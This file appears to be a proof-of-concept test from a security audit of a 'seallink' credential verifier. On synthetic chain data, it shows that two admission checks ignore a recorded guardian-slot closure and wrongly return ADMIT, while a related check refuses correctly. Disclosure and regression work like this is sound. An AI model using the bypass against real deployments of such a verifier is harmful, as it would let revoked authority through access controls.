#!/usr/bin/env python3
"""PoC for F-02 (NEW-S3-04, Class I BLOCKER):
admit_and_reserve and verify_session_open ignore already-persisted
guardian_slot SEAL_SPENT closures in FencedJournal after mempool halt eviction.

Root cause:
  tools/seallink_verifier.py:_verify_backing_grant_chain (L16252-16274)
  1. Calls verify_origin_and_status(..., journal=None) -> slot 1 looks "active".
  2. Calls verify_ward_approvals(root_grant, wstate, ...) against the
     journal=None wstate -> passes.
  3. Calls verify_origin_and_status(..., journal=journal) -> reads FencedJournal,
     sets wstate_j["slots"][1]["state"] = "halted" (oerr_j is None), assigns
     wstate = wstate_j, and NEVER re-calls verify_ward_approvals on wstate_j.

Negative control:
  verify_statement on the exact same FencedJournal and evicted ChainView
  re-validates ward approvals on wstate_j and returns REFUSE / GUARDIAN_INACTIVE.
"""
import copy
import hashlib
import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available(), "Draft 2020-12 jsonschema required"

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"
SIG_HEX = sv.make_segwit_input("0" * 64, 0, sighash=0x01)["witness"][0]


def _h32(tag: str) -> str:
    return hashlib.sha256(f"f02:{tag}".encode()).hexdigest()


def _bh(h: int) -> str:
    return _h32(f"bh-{h}")


def _kp(tag: str) -> dict:
    sk = sl.deterministic_privkey(f"f02:{tag}")
    pk33 = sl.compressed_pubkey(sk)
    xonly = sl.xonly_pubkey(sk)
    owner_pol = {"kind": "key", "pk": pk33}
    p2wpkh_spk = sl.compile_script_policy(owner_pol)[0].hex()
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": xonly,
        "owner_pol": owner_pol,
        "p2wpkh_spk": p2wpkh_spk,
    }


def _make_chain(tip_h: int = 750000, now: int = 1800000000) -> dict:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = _kp("default-funder")
    fund_txid = _h32("default-fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_txid: {
                "block_hash": _bh(tip_h - 2500),
                "block_time": btimes[str(tip_h - 2500)],
                "confirmed_height": tip_h - 2500,
                "inputs": [],
                "outputs": {
                    "0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 100000}
                },
            }
        },
        "_fund_txid": fund_txid,
        "_fund_k": fund_k,
    }


def _clean_ch(ch: dict) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def _w_input(ch: dict, prev_txid=None, prev_vout: int = 0, key_info=None) -> dict:
    if prev_txid is None:
        prev_txid, key_info = ch["_fund_txid"], ch["_fund_k"]
    pout = ch["txs"][prev_txid]["outputs"][str(prev_vout)]
    if key_info is not None:
        return sv.make_segwit_input(
            prev_txid,
            prev_vout,
            witness_extra=[key_info["pk33"]],
            prevout_script_pubkey_hex=pout["script_pubkey_hex"],
        )
    return sv.make_segwit_input(
        prev_txid, prev_vout, prevout_script_pubkey_hex=pout["script_pubkey_hex"]
    )


def _add_tx(ch: dict, txid: str, h, outputs: dict, inputs=None, opreturn_hex=None, version: int = 2) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    tx = {
        "inputs": inputs if inputs is not None else [_w_input(ch)],
        "outputs": outs,
        "version": version,
    }
    if h is not None:
        tx["confirmed_height"] = h
        tx["block_hash"] = _bh(h)
        tx["block_time"] = ch["block_times"][str(h)]
    else:
        tx["in_mempool"] = True
    ch["txs"][txid] = tx


def _add_name(ch: dict, name: str, reg: dict, owner_pol: dict, val_dict: dict, first_h: int = 748000, upd_h: int = 748100) -> dict:
    rec = sv.make_name_history(name, reg, owner_pol, val_dict, first_height=first_h, update_height=upd_h)
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = _bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec
    return rec


def main() -> None:
    ki_o, ki_cred = _kp("oi-o"), _kp("oi-cred")
    kd, ka, kc = _kp("disp"), _kp("arb"), _kp("chal")
    kg1_o, kg1_gr, kg1_s = _kp("g1-o"), _kp("g1-gr"), _kp("g1-s")
    kw_o = _kp("ward-o")
    k_bs, k_ss = _kp("bseal"), _kp("sseal")
    k_host_o, k_host_r = _kp("host-o"), _kp("host-r")
    k_rec_a = _kp("rec-a")
    k_gs_f, k_gs_s = _kp("gs-f"), _kp("gs-s")
    k_peer = _kp("peer-o")

    iss_reg = {"txid": _h32("oi-fu"), "vout": 0}
    iss_pin = {"name": "id/reg", "registration": iss_reg}
    iss_role_pin = {
        "name": "id/reg",
        "owner_policy": ki_o["owner_pol"],
        "registration": iss_reg,
        "role_policy": {"m": 1, "pks": [ki_cred["xonly"]]},
    }
    g1_reg = {"txid": _h32("g1-fu"), "vout": 0}
    g1_pin = {"name": "id/g1", "owner_policy": kg1_o["owner_pol"], "registration": g1_reg}
    w_reg = {"txid": _h32("w-fu"), "vout": 0}
    host_reg = {"txid": _h32("host-fu"), "vout": 0}
    host_pin = {"name": "id/qhost", "owner_policy": k_host_o["owner_pol"], "registration": host_reg}
    peer_reg = {"txid": _h32("peer-fu"), "vout": 0}
    peer_pin = {"name": "id/peer", "owner_policy": k_peer["owner_pol"], "registration": peer_reg}

    vac_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], ka["pk33"])}
    vac_spk, vac_ws = sl.compile_script_policy(vac_pol)
    vac_spk_h = vac_spk.hex()
    act1_pol = {"kind": "branch", "template": "either_of_2", "keys": sl.canonical_branch_pair(kd["pk33"], kg1_s["pk33"])}
    act1_spk, act1_ws = sl.compile_script_policy(act1_pol)
    act1_spk_h = act1_spk.hex()

    j_scope = ("main", GENESIS)

    def make_scenario(mempool_halt: bool = False):
        ch = _make_chain(tip_h=750000)
        _add_name(ch, "id/reg", iss_reg, ki_o["owner_pol"], {"link": {"cred": ki_cred["xonly"]}})
        _add_name(ch, "id/qhost", host_reg, k_host_o["owner_pol"], {"link": {"exec": k_host_r["xonly"]}})
        _add_name(ch, "id/g1", g1_reg, kg1_o["owner_pol"], {"link": {"grant": kg1_gr["xonly"]}})

        bseal_tx, sseal_tx, ros_tx, vac1_tx, rseal_tx = [_h32(x) for x in ("bs", "ss", "ros", "vac1", "rs")]
        _add_tx(ch, bseal_tx, 748200, {"0": {"script_pubkey_hex": k_bs["p2wpkh_spk"], "value_sat": 1000}})
        _add_tx(ch, sseal_tx, 748200, {"0": {"script_pubkey_hex": k_ss["p2wpkh_spk"], "value_sat": 1000}})
        _add_tx(ch, ros_tx, 748200, {"0": {"script_pubkey_hex": vac_spk_h, "value_sat": 1000}})
        _add_tx(ch, vac1_tx, 748200, {"0": {"script_pubkey_hex": vac_spk_h, "value_sat": 1000}})
        _add_tx(ch, rseal_tx, 748200, {"0": {"script_pubkey_hex": vac_spk_h, "value_sat": 1000}})

        disc1 = _h32("d1")
        q_rule = {"den": 1, "min": 1, "num": 1}
        w_orig_p = {
            "binding_seal": {"script_policy": k_bs["owner_pol"], "txid": bseal_tx, "vout": 0},
            "claims": {"intended_name": "id/ward1", "intended_owner_policy": kw_o["owner_pol"]},
            "genesis": GENESIS,
            "guardian_policy": {
                "appointment_delay_blocks": 144,
                "arbiter_pk": ka["pk33"],
                "challenger_pk": kc["pk33"],
                "disposer_pk": kd["pk33"],
                "quorums": {
                    "contract_assent": q_rule,
                    "custody_change": q_rule,
                    "effect_grant": q_rule,
                    "routine_read": q_rule,
                },
                "revision": 1,
                "revision_size": 1,
                "roster_seal": {"script_policy": vac_pol, "txid": ros_tx, "vout": 0},
                "slots": [
                    {
                        "initial_guardian_commitment": sl.clause_commit(disc1, g1_pin),
                        "slot": 1,
                        "vacant_utxo": {"txid": vac1_tx, "vout": 0},
                    }
                ],
            },
            "issuer": iss_role_pin,
            "name_recovery": {
                "arbiter_pk": ka["pk33"],
                "delay_blocks": 144,
                "disposer_pk": kd["pk33"],
                "mode": "dual_party_delayed",
                "recovery_seal": {"script_policy": vac_pol, "txid": rseal_tx, "vout": 0},
            },
            "network": "main",
            "origin_class": "agent",
            "request_sha256": _h32("w-req"),
            "status_seal": {"script_policy": k_ss["owner_pol"], "txid": sseal_tx, "vout": 0},
            "subject_initial_key": kw_o["xonly"],
            "type": "seallink-origin/1",
        }
        w_orig_env = sl.sign_envelope(w_orig_p, [ki_cred["sk"]])
        w_oid = sl.object_id(w_orig_p)
        w_atx = _h32("w-atx")
        _add_tx(ch, w_atx, 748300, {}, opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(w_orig_env)).hex())

        w_bnd = {
            "binding_mode": "initial",
            "genesis": GENESIS,
            "name": "id/ward1",
            "network": "main",
            "origin_id": w_oid,
            "owner_policy": kw_o["owner_pol"],
            "registration": w_reg,
            "seq": 1,
            "type": "seallink-name-binding/1",
        }
        w_bind_tx = _h32("w-btx")
        ch["txs"][bseal_tx]["outputs"]["0"]["spent_by_txid"] = w_bind_tx
        _add_tx(
            ch,
            w_bind_tx,
            748500,
            {},
            inputs=[_w_input(ch, bseal_tx, 0, key_info=k_bs)],
            opreturn_hex=sl.encode_opreturn(0x0C, sl.object_id(w_bnd), reg_txid_hex=w_reg["txid"], reg_vout=w_reg["vout"]).hex(),
        )

        w_man = {
            "network": "main",
            "owner": "id/ward1",
            "providers": [{"label": "work", "provider": host_pin, "service_type": "mail"}],
            "seq": 1,
            "type": "seallink-manifest/1",
        }
        w_man_h = sl.content_addr(w_man)
        _add_name(ch, "id/ward1", w_reg, kw_o["owner_pol"], {"link": {"origin": w_oid}, "m": {"h": w_man_h, "s": 1}}, first_h=748400, upd_h=748600)

        g1_rec_p = {
            "activation_mode": "initial",
            "active_policy": act1_pol,
            "active_vout": 1,
            "genesis": GENESIS,
            "guardian": g1_pin,
            "issuer": iss_role_pin,
            "network": "main",
            "origin_id": w_oid,
            "prev_outpoint": {"txid": vac1_tx, "vout": 0},
            "revision": 1,
            "slot": 1,
            "term": {"mode": "indefinite"},
            "type": "seallink-guardian/1",
        }
        g1_rec_env = sl.sign_envelope(g1_rec_p, [ki_cred["sk"]])
        g1_as_p = {
            "expires_at": ch["block_times"]["748700"] + 3600,
            "genesis": GENESIS,
            "issued_at": ch["block_times"]["748700"] - 60,
            "network": "main",
            "nonce": _h32("g1-an"),
            "party_id": "g1",
            "party_name": "id/g1",
            "party_role": "guardian",
            "target_id": sl.object_id(g1_rec_p),
            "target_type": "seallink-guardian/1",
            "type": "seallink-assent/1",
        }
        g1_as_env = sl.sign_envelope(g1_as_p, [kg1_gr["sk"]])
        act1_tx = _h32("act1")
        ch["txs"][vac1_tx]["outputs"]["0"]["spent_by_txid"] = act1_tx
        _add_tx(
            ch,
            act1_tx,
            748700,
            {"1": {"script_pubkey_hex": act1_spk_h, "value_sat": 1000}},
            inputs=[{"prev_txid": vac1_tx, "prev_vout": 0, "script_sig_hex": "", "witness": ["", SIG_HEX, SIG_HEX, vac_ws.hex()]}],
            opreturn_hex=sl.encode_opreturn(0x12, sl.content_addr(g1_rec_env)).hex(),
        )

        if mempool_halt:
            halt_tx = _h32("halt-mp")
            ch["txs"][act1_tx]["outputs"]["1"]["spent_by_txid"] = halt_tx
            _add_tx(
                ch,
                halt_tx,
                None,
                {"0": {"script_pubkey_hex": vac_spk_h, "value_sat": 900}},
                inputs=[{"prev_txid": act1_tx, "prev_vout": 1, "script_sig_hex": "", "witness": [SIG_HEX, "01", act1_ws.hex()]}],
            )

        ob = {
            "guardian_assents": [g1_as_env],
            "guardian_records": [g1_rec_env],
            "initial_guardian_disclosures": {"1": {"salt_hex": disc1}},
            "name_binding": w_bnd,
            "name_binding_txid": w_bind_tx,
            "origin": w_orig_env,
            "origin_anchor_txid": w_atx,
        }

        q_seal_pol = k_gs_s["owner_pol"]
        q_f_spk = k_gs_f["p2wpkh_spk"]
        q_s_spk = k_gs_s["p2wpkh_spk"]
        w_f, w_stx, w_itx = _h32("wf"), _h32("wstx"), _h32("witx")
        w_g_p = {
            "capabilities": [
                {
                    "action": "mail/read",
                    "quotas": [
                        {
                            "kind": "seallink/count",
                            "max": "5",
                            "resource": "mailbox:id/ward1:work",
                            "unit": "calls",
                            "window": "term",
                        }
                    ],
                    "target": "mailbox:id/ward1:work",
                    "where": {"folder": {"eq": "Invoices"}},
                }
            ],
            "executor": {"key": k_host_r["xonly"], "name": "id/qhost"},
            "genesis": GENESIS,
            "guardian_context": {"event_class": "effect_grant", "origin_id": w_oid, "revision": 1, "ward_name": "id/ward1"},
            "issuer": {"name": "id/ward1", "owner_policy": kw_o["owner_pol"], "registration": w_reg},
            "network": "main",
            "not_after_height": 755000,
            "not_before_height": 749990,
            "recent_block": _bh(749990),
            "recipient": {"key": k_rec_a["xonly"], "mode": "key"},
            "revocation": {"construction": "W", "kind": "revocable", "mode": "seal", "seal": {"script_policy": q_seal_pol, "txid": w_stx, "vout": 0}},
            "type": "seallink-grant/1",
        }
        d1 = sl.guardian_approval_digest(w_g_p, 1, "id/g1")
        w_g_env = {
            "guardian_approvals": [
                {
                    "guardian_name": "id/g1",
                    "revision": 1,
                    "signatures": {
                        "policy": {"m": 1, "pks": [kg1_gr["xonly"]]},
                        "sigs": [{"pk": kg1_gr["xonly"], "sig": sl.schnorr_sign(d1, kg1_gr["sk"])}],
                    },
                    "slot": 1,
                }
            ],
            "payload": w_g_p,
        }
        w_gid = sl.object_id(w_g_p)
        w_idig = sl.signing_digest(
            {"genesis": GENESIS, "grant_content_addr": sl.content_addr(w_g_env), "grant_id": w_gid, "type": "seallink-issuance/1"}
        ).hex()
        _add_tx(ch, w_f, 749980, {"0": {"script_pubkey_hex": q_f_spk, "spent_by_txid": w_stx, "value_sat": 10000}})
        _add_tx(
            ch,
            w_stx,
            749991,
            {
                "0": {"script_pubkey_hex": q_s_spk, "value_sat": 546},
                "1": {"script_pubkey_hex": q_f_spk, "spent_by_txid": w_itx, "value_sat": 546},
            },
            inputs=[sv.make_segwit_input(w_f, 0, witness_extra=[k_gs_f["pk33"]], prevout_script_pubkey_hex=q_f_spk)],
        )
        _add_tx(
            ch,
            w_itx,
            749992,
            {},
            inputs=[sv.make_segwit_input(w_stx, 1, witness_extra=[k_gs_f["pk33"]], prevout_script_pubkey_hex=q_f_spk)],
            opreturn_hex=sl.encode_opreturn(0x01, w_idig).hex(),
        )

        ecfg = {
            "actions": ["mail/read"],
            "key": k_host_r["xonly"],
            "mailbox_bindings": {"mailbox:id/ward1:work": {"origin_id": w_oid}},
            "name": "id/qhost",
            "pin": host_pin,
        }
        bundle = {"grants": [w_g_env], "manifests": {w_man_h: w_man}, "origin_bundle": ob}
        return ch, ob, bundle, ecfg, w_oid, w_gid, w_itx

    v = sv.Tier1Verifier(
        operator_min_depth=6,
        trusted_origin_issuer_pins=[iss_pin],
        enabled_modules=sv.ALL_OPTIONAL_MODULES,
    )

    ch0, ob0, b0, ecfg0, w_oid, w_gid, w_itx = make_scenario(mempool_halt=False)
    ch_mp, ob_mp, *_ = make_scenario(mempool_halt=True)

    def make_inv(tag: str) -> dict:
        inv_p = {
            "action": "mail/read",
            "arguments": {"folder": "Invoices", "message_id": f"m-{tag}"},
            "executor": {"key": k_host_r["xonly"], "name": "id/qhost"},
            "exp": ch0["now"] + 300,
            "genesis": GENESIS,
            "iat": ch0["now"],
            "network": "main",
            "nonce": _h32(f"inv-n-{tag}"),
            "proof_path": [{"grant_id": w_gid, "issuance_txid": w_itx}],
            "target": "mailbox:id/ward1:work",
            "type": "seallink-invocation/1",
        }
        return sl.sign_envelope(inv_p, [k_rec_a["sk"]])

    def make_session_open(tag: str) -> dict:
        so_p = {
            "executor": {"key": k_host_r["xonly"], "name": "id/qhost"},
            "exp": ch0["now"] + 300,
            "genesis": GENESIS,
            "iat": ch0["now"],
            "network": "main",
            "nonce": _h32(f"so-n-{tag}"),
            "op": "open",
            "proof_path": [{"grant_id": w_gid, "issuance_txid": w_itx}],
            "quotas": [
                {
                    "kind": "seallink/count",
                    "max": "1",
                    "resource": "mailbox:id/ward1:work",
                    "unit": "calls",
                    "window": "term",
                }
            ],
            "slot_binding": _h32(f"sb-{tag}"),
            "type": "seallink-session-open/1",
        }
        return sl.sign_envelope(so_p, [k_rec_a["sk"]])

    st_p = {
        "genesis": GENESIS,
        "guardian_context": {"event_class": "contract_assent", "origin_id": w_oid, "revision": 1, "ward_name": "id/ward1"},
        "issuer": {"name": "id/ward1", "owner_policy": kw_o["owner_pol"], "registration": w_reg},
        "network": "main",
        "not_after": ch0["now"] + 3600,
        "not_before": ch0["now"] - 60,
        "seq": 1,
        "statement_kind": "identity-link",
        "subject": {"peer": peer_pin, "relation": "contact"},
        "type": "seallink-statement/1",
    }
    st_dig = sl.guardian_approval_digest(st_p, 1, "id/g1")
    st_env = {
        "guardian_approvals": [
            {
                "guardian_name": "id/g1",
                "revision": 1,
                "signatures": {
                    "policy": {"m": 1, "pks": [kg1_gr["xonly"]]},
                    "sigs": [{"pk": kg1_gr["xonly"], "sig": sl.schnorr_sign(st_dig, kg1_gr["sk"])}],
                },
                "slot": 1,
            }
        ],
        "payload": st_p,
    }

    # Baseline sanity check: unhalted guardian with clean journal -> ADMIT
    j_clean = sv.FencedJournal(_h32("j-clean"), chain_scope=j_scope)
    r_base = v.admit_and_reserve(make_inv("base"), b0, _clean_ch(ch0), j_clean, ecfg0, actual_message_meta={"folder": "Invoices"})
    assert r_base.verdict == "ADMIT", f"Baseline admit_and_reserve failed: {r_base}"
    r_st_base = v.verify_statement(st_env, _clean_ch(ch0), journal=None, origin_bundle=ob0)
    assert r_st_base.verdict == "ADMIT", f"Baseline verify_statement failed: {r_st_base}"

    # Step 1: Persist durable guardian_slot SEAL_SPENT closure in j_b during mempool halt
    j_b = sv.FencedJournal(_h32("j-persisted"), chain_scope=j_scope)
    wst_mp, err_mp = v.verify_origin_and_status(ob_mp, _clean_ch(ch_mp), journal=j_b)
    assert err_mp is None and wst_mp["slots"][1]["state"] == "halted"
    assert len(j_b.closures) == 1
    closure = next(iter(j_b.closures.values()))
    assert closure["cause"] == "SEAL_SPENT"
    assert closure["subject"]["subject_kind"] == "guardian_slot"

    # Step 2: After mempool halt eviction (ch0 unspent), verify_origin_and_status still sees slot 1 HALTED
    wst_ev, err_ev = v.verify_origin_and_status(ob0, _clean_ch(ch0), journal=j_b)
    assert err_ev is None and wst_ev["slots"][1]["state"] == "halted"

    # EXPLOIT 1: admit_and_reserve ignores the already-persisted guardian_slot SEAL_SPENT closure!
    r_admit_bypass = v.admit_and_reserve(
        make_inv("bypass"), b0, _clean_ch(ch0), j_b, ecfg0, actual_message_meta={"folder": "Invoices"}
    )
    print(f"EXPLOIT admit_and_reserve (persisted SEAL_SPENT in j_b): {r_admit_bypass.verdict} {r_admit_bypass.refusal_code}")
    assert r_admit_bypass.verdict == "ADMIT" and r_admit_bypass.refusal_code is None

    # EXPLOIT 2: verify_session_open ALSO ignores the already-persisted guardian_slot SEAL_SPENT closure!
    r_session_bypass = v.verify_session_open(make_session_open("bypass"), b0, _clean_ch(ch0), j_b, ecfg0)
    print(f"EXPLOIT verify_session_open (persisted SEAL_SPENT in j_b): {r_session_bypass.verdict} {r_session_bypass.refusal_code}")
    assert r_session_bypass.verdict == "ADMIT" and r_session_bypass.refusal_code is None

    # NEGATIVE CONTROL: verify_statement on the EXACT SAME FencedJournal j_b and ch0 refuses GUARDIAN_INACTIVE!
    r_stmt_neg = v.verify_statement(st_env, _clean_ch(ch0), journal=j_b, origin_bundle=ob0)
    print(f"NEG_CTRL verify_statement (exact same j_b and ch0): {r_stmt_neg.verdict} {r_stmt_neg.refusal_code}")
    assert r_stmt_neg.verdict == "REFUSE" and r_stmt_neg.refusal_code == "GUARDIAN_INACTIVE"

    print("PASS: poc_02_guardian_closure_bypass")


if __name__ == "__main__":
    main()
